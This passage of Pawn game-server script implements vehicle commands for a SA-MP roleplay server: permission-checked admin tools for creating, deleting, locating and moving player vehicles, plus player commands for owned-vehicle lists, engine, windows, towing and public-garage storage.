	if(color1 < 0 || color1 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");
	if(color2 < 0 || color2 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");

	VehicleImport_Create(otherid, model[0], FACTION_NONE, 0.0, 0.0, 0.0, 0.0, color1, color2, 10000);
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" created vehicle "YELLOW"%s (%d, %d)"GRAY" for "YELLOW"%s(%d).", GetAdminName(playerid), GetVehicleModelName(model[0]), color1, color2, GetRPName(otherid), otherid);

	static tmp[128];
	format(tmp, sizeof(tmp), "Used cmd /amakepv to create vehicle %s and gave it to %s.", GetVehicleModelName(model[0]), AccountData[otherid][pName]);
	AddAdminLog(AccountData[playerid][pName], AccountData[playerid][pUCP], GetStaffRank(playerid), tmp);
	return 1;
}

alias:deletepv("destroypv", "dpv", "vdelete")
CMD:deletepv(playerid, params[])
{
	if(CheckAdmin(playerid, 4))
		return PermissionError(playerid);
	
	if(isnull(params))
		return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/destroypv [VID Vehicles]");
	
	if(strval(params) == INVALID_VEHICLE_ID)
		return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid VID Vehicles!");
	
	if(Vehicle_GetID(strval(params)) != -1)
	{
		Vehicle_Delete(Vehicle_GetID(strval(params)));
		SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" destroyed vehicle ID:"YELLOW" %d.", GetAdminName(playerid), strval(params));
	}
	else 
		ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid Player Vehicle ID!");
	
	static tmp[128];
	format(tmp, sizeof(tmp), "Used cmd /deletepv to delete vehicle vID: %d.", strval(params));
	AddAdminLog(AccountData[playerid][pName], AccountData[playerid][pUCP], GetStaffRank(playerid), tmp);
	return 1;
}

alias:avehlist("apv")
CMD:avehlist(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1 && AccountData[playerid][pTheStars] < 1)
		return PermissionError(playerid);
	new 
		otherid,
		CMDString[3056],
		bool: found = false 
	;
	if(sscanf(params, "u", otherid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/apv [playerid/Name]");
	if(otherid == INVALID_PLAYER_ID || !IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");

	static frmtxt[255];
	format(CMDString,sizeof(CMDString),"VID\tVehicle Model(Database ID)\tLicense Plate\t/Rental/Status/\n");
	foreach(new iter : PvtVehicles)
	{
		if(PlayerVehicle[iter][pVehExists])
		{
			if(IsValidVehicle(PlayerVehicle[iter][pVehPhysic]) || !IsValidVehicle(PlayerVehicle[iter][pVehPhysic]))
			{
				if(PlayerVehicle[iter][pVehOwnerID] == GetUCPSQLID(otherid))
				{
					if(strcmp(PlayerVehicle[iter][pVehPlate], "-") || strcmp(PlayerVehicle[iter][pVehPlate], "-"))
					{
						new currentTime = PlayerVehicle[iter][pVehRentTime] - gettime();
						new hours = (currentTime % 86400) / 3600;
						new minutes = (currentTime % 3600) / 60;
						new seconds = currentTime % 60;
						format(frmtxt, sizeof(frmtxt), "%d Hours %d Minutes %d Seconds", hours, minutes, seconds);

						if(PlayerVehicle[iter][pVehRental] != -1 && PlayerVehicle[iter][pVehRentTime] > 0)
						{
							format(CMDString, sizeof(CMDString), "%s%d\t%s(%d)\t%s\t%s/%s\n", CMDString, PlayerVehicle[iter][pVehPhysic], GetVehicleModelName(PlayerVehicle[iter][pVehModelID]), PlayerVehicle[iter][pVehID], PlayerVehicle[iter][pVehPlate], frmtxt, GetMyVehicleStatus(iter, "Spawned"));
						}
						else 
						{
							format(CMDString, sizeof(CMDString), "%s%d\t%s(%d)\t%s\t"GREEN"Owned"WHITE"/%s\n", CMDString, PlayerVehicle[iter][pVehPhysic], GetVehicleModelName(PlayerVehicle[iter][pVehModelID]), PlayerVehicle[iter][pVehID], PlayerVehicle[iter][pVehPlate], GetMyVehicleStatus(iter, "Spawned"));
						}
						found = true;
					}
					else
					{
						if(PlayerVehicle[iter][pVehRental] != -1 && PlayerVehicle[iter][pVehRentTime] > 0)
						{
							format(CMDString, sizeof(CMDString), "%s%d\t%s(%d)\t%s\t%s/%s\n", CMDString, PlayerVehicle[iter][pVehPhysic], GetVehicleModelName(PlayerVehicle[iter][pVehModelID]), PlayerVehicle[iter][pVehID], PlayerVehicle[iter][pVehPlate], frmtxt, GetMyVehicleStatus(iter, "Spawned"));
						}
						else 
						{
							format(CMDString, sizeof(CMDString), "%s%d\t%s(%d)\t%s\t"GREEN"Owned"WHITE"/%s\n", CMDString, PlayerVehicle[iter][pVehPhysic], GetVehicleModelName(PlayerVehicle[iter][pVehModelID]), PlayerVehicle[iter][pVehID], PlayerVehicle[iter][pVehPlate], GetMyVehicleStatus(iter, "Spawned"));
						}
						found = true;
					}
				}
			}
		}
	}
	if(found)
		ShowPlayerDialog(playerid, DIALOG_UNUSED, DIALOG_STYLE_TABLIST_HEADERS, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Player Vehicle", CMDString, "Close", "");
	else 
		ShowTDN(playerid, NOTIFICATION_WARNING, "That player does not own any vehicles!");
	return 1;
}

CMD:aveh(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1)
		return PermissionError(playerid);

	new vehicleid = GetNearestVehicleToPlayer(playerid, 5.0, false);

	if(vehicleid == INVALID_VEHICLE_ID)
		return ShowTDN(playerid, NOTIFICATION_ERROR, "You are not near any vehicle.");
	
	SendClientMessageEx(playerid, X11_YELLOW, "[AdmCmd]"RED" %s"ARWIN1" Vehicle near you VID: "YELLOW"%d - %s(%d).", GetAdminName(playerid), vehicleid, GetVehicleName(vehicleid), GetVehicleModel(vehicleid));
	return 1;
}

CMD:sendveh(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1 && AccountData[playerid][pTheStars] < 1) return PermissionError(playerid);

	new otherid, VID, Float:x, Float:y, Float:z;
	if(sscanf(params, "ud", otherid, VID)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/sendveh [name/playerid] [vID]~n~/apv - mencari VID pemain");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if(!IsValidVehicle(VID)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid VID!");

	GetPlayerPos(otherid, x, y, z);
	SetVehiclePos(VID, x, y, z + 0.5);
	SetVehicleVirtualWorld(VID, GetPlayerVirtualWorld(otherid));
	LinkVehicleToInterior(VID, GetPlayerInterior(otherid));
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" sent vehicle "YELLOW"%d - %s(%d)"ARWIN1" to "YELLOW"%s(%d) - %s", AccountData[playerid][pAdminname], VID, GetVehicleName(VID), GetVehicleModel(VID), AccountData[otherid][pName], otherid, GetLocation(x, y, z));
	return 1;
}

alias:getveh("vget")
CMD:getveh(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1 && AccountData[playerid][pTheStars] < 1) return PermissionError(playerid);

	new VID, Float:x, Float:y, Float:z;
	if(sscanf(params, "d", VID)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/getveh [VID]~n~/apv - mencari VID pemain");
	if(VID == INVALID_VEHICLE_ID || !IsValidVehicle(VID)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid VID!");
	GetPlayerPos(playerid, z, z, z);

	GetXYInFrontOfPlayer(playerid, x, y, 3.0);
	SetVehiclePos(VID, x, y, z);

	SetVehicleVirtualWorld(VID, GetPlayerVirtualWorld(playerid));
	LinkVehicleToInterior(VID, GetPlayerInterior(playerid));
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" pulled vehicle "YELLOW"%d - %s(%d)"ARWIN1" to %s", AccountData[playerid][pAdminname], VID, GetVehicleName(VID), GetVehicleModel(VID), GetLocation(x, y, z));
	return 1;
}

CMD:gotoveh(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1 && AccountData[playerid][pTheStars] < 1)
		return PermissionError(playerid);

	new vehid, Float:posisiX, Float:posisiY, Float:posisiZ;
	if(sscanf(params, "d", vehid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/gotoveh [vehid] | /apv - for find vehid");
	if(vehid == INVALID_VEHICLE_ID) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid id");
	if(!IsValidVehicle(vehid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid vehicle ID");
	
	GetVehiclePos(vehid, posisiX, posisiY, posisiZ);
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" teleported to vehicle "YELLOW"VID %d - %s(%d)"ARWIN1". Location %s", GetAdminName(playerid), vehid, GetVehicleName(vehid), GetVehicleModel(vehid), GetLocation(posisiX, posisiY, posisiZ));
	SetPlayerPosition(playerid, posisiX, posisiY, posisiZ+3.0, 4.0, 0);
	SetPlayerVirtualWorld(playerid, GetVehicleVirtualWorld(vehid));
	AccountData[playerid][pInDoor] = -1;
    AccountData[playerid][pInHouse] = -1;
    AccountData[playerid][pInBiz] = -1;
    AccountData[playerid][pInFamily] = -1;
    AccountData[playerid][pInRusun] = -1;
	return 1;
}

CMD:respawnveh(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1)
		return PermissionError(playerid);

	new vehid, Float:posisiX, Float:posisiY, Float:posisiZ;
	if(sscanf(params, "d", vehid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/respawnveh [vehid] | /apv - for find vehid");
	if(vehid == INVALID_VEHICLE_ID) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid id");
	if(!IsValidVehicle(vehid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid vehicle ID");
	GetVehiclePos(vehid, posisiX, posisiY, posisiZ);
	if(IsVehicleEmpty(vehid))
	{
		SetTimerEx("RespawnPV", 3000, false, "d", vehid);
		Info(playerid, "You respawned vehicle at location %s (vehicle id: %d).", GetLocation(posisiX, posisiY, posisiZ), vehid);
	}
	else ShowTDN(playerid, NOTIFICATION_ERROR, "This vehicle is in use by someone.");
	return 1;
}

CMD:myv(playerid, params[])
{
	if(!AccountData[playerid][IsLoggedIn]) return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be connected to the server!");
	if(!GetOwnedVeh(playerid)) return ShowPlayerDialog(playerid, DIALOG_UNUSED, DIALOG_STYLE_MSGBOX, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Vehicle Ownership", "You do not own any vehicles!", "Close", "");

	new count = GetOwnedVeh(playerid);
	static 
		vid,
		list[512],
		CMDString[4056],
		Status1[512],
		StatusSpawn[512],
		PlateStatus[128]
	;

	CMDString = "";
	strcat(CMDString, "VID\tModel(Database ID)\tPlate(Expiration)\tRental/Status/\n", sizeof(CMDString));
	Loop(itt, (count + 1), 1)
	{
		vid = ReturnPlayerVehID(playerid, itt);

		if(PlayerVehicle[vid][pVehPlateOwn]) {
			format(PlateStatus, sizeof(PlateStatus), "- ("DARKRED"Permanent"WHITE")");
		} else {
			format(PlateStatus, sizeof(PlateStatus), " (Empty)");
		}

		if(PlayerVehicle[vid][pVehPhysic] == INVALID_VEHICLE_ID) {
			format(StatusSpawn, sizeof(StatusSpawn), "[Despawned]");
		} else {
			format(StatusSpawn, sizeof(StatusSpawn), "%d", PlayerVehicle[vid][pVehPhysic]);
		}

		if(PlayerVehicle[vid][pVehRental] > 0 && PlayerVehicle[vid][pVehRentTime] != 0) {
			new currentTime = PlayerVehicle[vid][pVehRentTime] - gettime();
			new hours = (currentTime % 86400) / 3600;
			new minutes = (currentTime % 3600) / 60;
			new seconds = currentTime % 60;

			format(Status1, sizeof(Status1), "%d Hours %d Minutes %d Seconds", hours, minutes, seconds);
		} else {
			format(Status1, sizeof(Status1), ""GREEN"Owned");
		}

		if(itt == count)
		{
			format(list, sizeof(list), "%s\t%s [%d]\t%s %s\t%s"WHITE"/%s/\n", StatusSpawn, GetVehicleModelName(PlayerVehicle[vid][pVehModelID]), PlayerVehicle[vid][pVehID], PlayerVehicle[vid][pVehPlate], PlateStatus, Status1, GetMyVehicleStatus(vid, "Spawned"));
		}
		else format(list, sizeof(list), "%s\t%s [%d]\t%s %s\t%s"WHITE"/%s/\n", StatusSpawn, GetVehicleModelName(PlayerVehicle[vid][pVehModelID]), PlayerVehicle[vid][pVehID], PlayerVehicle[vid][pVehPlate], PlateStatus, Status1, GetMyVehicleStatus(vid, "Spawned"));
		strcat(CMDString, list);
	}
	ShowPlayerDialog(playerid, DialogMyVeh, DIALOG_STYLE_TABLIST_HEADERS, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Vehicle Ownership", CMDString, "Find", "Cancel");
	return 1;
}

CMD:en(playerid, params[])
{
	if(AccountData[playerid][pTurningEngine])
		return ShowTDN(playerid, NOTIFICATION_WARNING, "You are starting the engine, please wait!");
	
	new vehid = GetPlayerVehicleID(playerid);
	if(IsPlayerInAnyVehicle(playerid) && GetPlayerState(playerid) == PLAYER_STATE_DRIVER)
	{
		if(!IsEngineVehicle(vehid))
			return ShowTDN(playerid, NOTIFICATION_ERROR, "This is not a motorized vehicle!");
		
		if(GetEngineStatus(vehid))
		{
			SwitchVehicleEngine(vehid, false);
			SendRPMeAboveHead(playerid, "engine off", X11_LIGHTGREEN);
		}
		else 
		{
			SendRPMeAboveHead(playerid, "tries to start the vehicle's engine", X11_PLUM1);
			AccountData[playerid][pTurningEngine] = true;
			SetTimerEx("EngineStatus", 2500, false, "id", playerid, vehid);
		}
	}
	else ShowTDN(playerid, NOTIFICATION_ERROR, "Anda No berada didalam Vehicle apapun!");
	return 1;
}

CMD:windows(playerid, params[])
{
	new vehicleid = GetPlayerVehicleID(playerid);
	new vehicle_index = Vehicle_ReturnID(vehicleid);

	if(vehicle_index == -1) return 1;
	if(!IsPlayerInAnyVehicle(playerid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be inside a vehicle to use this!");
	if(!IsFourWheelVehicle(vehicleid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "You can only use this in a 4-wheeled vehicle!");

	Dialog_Show(playerid, WindowsControl, DIALOG_STYLE_LIST, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Vehicle Windows Control", "Driver Seat\nPassenger Seat\nBack Left\nBack Right\nClose All", "Select", "Close");
	return 1;
}

Dialog:WindowsControl(playerid, response, listitem, inputtext[])
{
    if(response)
    {
        new vehicleid = GetPlayerVehicleID(playerid),
            driver, passenger, backleft, backright;

        GetVehicleParamsCarWindows(vehicleid, driver, passenger, backleft, backright);

        if(GetPlayerState(playerid) == PLAYER_STATE_DRIVER)
        {
            switch(listitem)
            {
                case 0: SetVehicleParamsCarWindows(vehicleid, !driver, passenger, backleft, backright);
                case 1: SetVehicleParamsCarWindows(vehicleid, driver, !passenger, backleft, backright);
                case 2: SetVehicleParamsCarWindows(vehicleid, driver, passenger, !backleft, backright);
                case 3: SetVehicleParamsCarWindows(vehicleid, driver, passenger, backleft, !backright);
                default: SetVehicleParamsCarWindows(vehicleid, !driver, !driver, !driver, !driver);
            }
            Info(playerid, "You toggled the windows.");
        }
    }
    return 1;
}

CMD:tow(playerid, params[]) 
{
	if(IsPlayerInAnyVehicle(playerid))
	{
		new carid = GetPlayerVehicleID(playerid);
		if(IsATowTruck(carid))
		{
			new closestcar = GetClosestCar(playerid, carid);

			if(GetDistanceToCar(playerid, closestcar) <= 8 && !IsTrailerAttachedToVehicle(carid)) 
			{
				ShowTDN(playerid, NOTIFICATION_SUKSES, "Successfully towed the vehicle!");
				AttachTrailerToVehicle(closestcar, carid);
				return 1;
			}
		}
		else
		{
			ShowTDN(playerid, NOTIFICATION_ERROR, "You must be driving a Tow Truck.");
			return 1;
		}
	}
	else
	{
		ShowTDN(playerid, NOTIFICATION_ERROR, "You must be driving a Tow Truck.");
		return 1;
	}
	return 1;
}

CMD:untow(playerid, params[])
{
	if(IsPlayerInAnyVehicle(playerid))
	{
		if(IsTrailerAttachedToVehicle(GetPlayerVehicleID(playerid)))
		{
			ShowTDN(playerid, NOTIFICATION_SUKSES, "Successfully detached the tow!");
			DetachTrailerFromVehicle(GetPlayerVehicleID(playerid));
		}
		else
		{
			ShowTDN(playerid, NOTIFICATION_ERROR, "The tow truck is empty!");
		}
	}
	else
	{
		ShowTDN(playerid, NOTIFICATION_ERROR, "You must be driving a Tow Truck.");
		return 1;
	}
	return 1;
}

/* Hooks */
hook OnPlayerKeyStateChange(playerid, newkeys, oldkeys)
{
	foreach(new id : PublicGarage)
	{
		if(newkeys & KEY_CROUCH && GetPlayerState(playerid) == PLAYER_STATE_DRIVER)
		{
			if(IsPlayerInRangeOfPoint(playerid, 2.5, PublicGarage[id][pgPOS][0], PublicGarage[id][pgPOS][1], PublicGarage[id][pgPOS][2]))
			{
				HideShortKey(playerid);
				
				new carid = -1, bool: found = false;
				if((carid = Vehicle_Nearest2(playerid)) != -1)
				{
					if(PlayerVehicle[carid][pVehOwnerID] != AccountData[playerid][pID]) return ShowTDN(playerid, NOTIFICATION_ERROR, "This vehicle is not yours!");
					if(PlayerVehicle[carid][pVehRental] != -1) return ShowTDN(playerid, NOTIFICATION_ERROR, "Rental vehicles cannot be stored!");
					if(PlayerVehicle[carid][pVehFaction] != FACTION_NONE) return ShowTDN(playerid, NOTIFICATION_ERROR, "Faction vehicles cannot be stored here!");

					Vehicle_GetStatus(carid);
					PlayerVehicle[carid][pVehParked] = id;

					found = true;

					RemovePlayerFromVehicle(playerid);
					SetTimerEx("InputVehicleToGarage", 2000, false, "d", carid);
				}
				if(!found) return false;
			}
		}
		if(newkeys & KEY_YES && GetPlayerState(playerid) == PLAYER_STATE_ONFOOT)
		{
			if(IsPlayerInRangeOfPoint(playerid, 2.5, PublicGarage[id][pgPOS][0], PublicGarage[id][pgPOS][1], PublicGarage[id][pgPOS][2]))
			{
				HideShortKey(playerid);
				
				if(!CountPlayerVehicleParked(playerid, id)) return ShowTDN(playerid, NOTIFICATION_WARNING, "You don't have any vehicles stored in this garage!");
				
				TakeVehicleFromGarage(playerid);

				/*new vehid, count = CountPlayerVehicleParked(playerid, id), lstr[596];
				format(lstr, sizeof(lstr), "No\tModel Vehicle\tNomor Plat\n");
				for(new itt; itt < count; itt ++)
				{
					vehid = ReturnAnyVehicleParked(playerid, itt, id);
					if(itt == count)
					{
						format(lstr, sizeof(lstr), "%s%d\t%s\t%s", lstr, itt+1, GetVehicleModelName(PlayerVehicle[vehid][pVehModelID]), PlayerVehicle[vehid][pVehPlate]);
					}
					else format(lstr, sizeof(lstr), "%s%d\t%s\t%s\n", lstr, itt+1, GetVehicleModelName(PlayerVehicle[vehid][pVehModelID]), PlayerVehicle[vehid][pVehPlate]);
				}
				AccountData[playerid][pPark] = id;
				ShowPlayerDialog(playerid, DIALOG_GARKOT_OUT, DIALOG_STYLE_TABLIST_HEADERS, "Garasi Umum - Ambil Vehicle", lstr, "Select", "Cancel");*/
			}
		}
	}
	return 1;
}

hook OnDialogResponse(playerid, dialogid, response, listitem, inputtext[])
{
	switch(dialogid)
	{
		case DIALOG_GARKOT_OUT:
		{
			if(!response) return ShowTDN(playerid, NOTIFICATION_INFO, "You have canceled the selection");
			if(AccountData[playerid][pInjured]) return ShowTDN(playerid, NOTIFICATION_ERROR, "You are unconscious!");
			if(listitem == -1) return ShowTDN(playerid, NOTIFICATION_ERROR, "You haven't selected a vehicle to take out!");

			new id = ReturnAnyVehicleParked(playerid, listitem, AccountData[playerid][pPark]);
			if(id == -1) return ShowTDN(playerid, NOTIFICATION_ERROR, "You haven't selected a vehicle to take out!");

			if(!IsPlayerInRangeOfPoint(playerid, 2.5, PublicGarage[AccountData[playerid][pPark]][pgPOS][0], PublicGarage[AccountData[playerid][pPark]][pgPOS][1], PublicGarage[AccountData[playerid][pPark]][pgPOS][2])) return ShowTDN(playerid, NOTIFICATION_ERROR, "You are not near a Public Garage!");
			if(PlayerVehicle[id][pVehOwnerID] != AccountData[playerid][pID]) return ShowTDN(playerid, NOTIFICATION_ERROR, "This vehicle is not yours!");
			PlayerVehicle[id][pVehParked] = -1;
			PlayerVehicle[id][pVehHouseGarage] = -1;
			PlayerVehicle[id][pVehHelipadGarage] = -1;
			PlayerVehicle[id][pVehFamiliesGarage] = -1;
			PlayerVehicle[id][pVehFactStored] = -1;

			if(PlayerVehicle[id][pVehLocked])
				PlayerVehicle[id][pVehLocked] = false;

			PlayerVehicle[id][pVehPos][0] = PublicGarage[AccountData[playerid][pPark]][pgSpawnPOS][0];
			PlayerVehicle[id][pVehPos][1] = PublicGarage[AccountData[playerid][pPark]][pgSpawnPOS][1];
			PlayerVehicle[id][pVehPos][2] = PublicGarage[AccountData[playerid][pPark]][pgSpawnPOS][2];
			PlayerVehicle[id][pVehPos][3] = PublicGarage[AccountData[playerid][pPark]][pgSpawnPOS][3];

			PlayerVehicle[id][pVehWorld] = PublicGarage[AccountData[playerid][pPark]][pgWorld];
            PlayerVehicle[id][pVehInterior] = PublicGarage[AccountData[playerid][pPark]][pgInterior];

			PlayerVehicle[id][pVehFuel] = PlayerVehicle[id][pVehFuel];
			PlayerVehicle[id][pVehHealth] = PlayerVehicle[id][pVehHealth];

			OnPlayerVehicleRespawn(id);

			SetTimerEx("ForcedPlayerHopInVehicle", 1500, false, "idd", playerid, PlayerVehicle[id][pVehPhysic], 0);
		}
	}
	return 1;
}
